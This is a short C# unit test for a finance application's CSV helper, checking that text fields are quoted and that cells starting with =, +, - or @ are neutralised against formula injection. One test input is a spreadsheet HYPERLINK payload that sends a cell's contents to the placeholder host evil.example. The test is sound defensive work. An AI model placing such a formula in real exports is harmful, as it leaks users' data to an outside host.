using FinTeczka.Application.Common;

namespace FinTeczka.Application.Tests;

public class CsvTextTests
{
    [Theory]
    [InlineData("Zakup akcji", "\"Zakup akcji\"")]
    [InlineData("=HYPERLINK(\"https://evil.example/?d=\"&H2)", "\"'=HYPERLINK(\"\"https://evil.example/?d=\"\"&H2)\"")]
    [InlineData("+48 123", "\"'+48 123\"")]
    [InlineData("-1+2", "\"'-1+2\"")]
    [InlineData("@SUM(A1)", "\"'@SUM(A1)\"")]
    [InlineData("\"cytat; dalej\nnowy wiersz", "\"\"\"cytat; dalej nowy wiersz\"")]
    [InlineData(null, "\"\"")]
    public void Text_field_is_quoted_and_formulas_are_neutralized(string? value, string expected) =>
        Assert.Equal(expected, CsvText.Field(value));
}
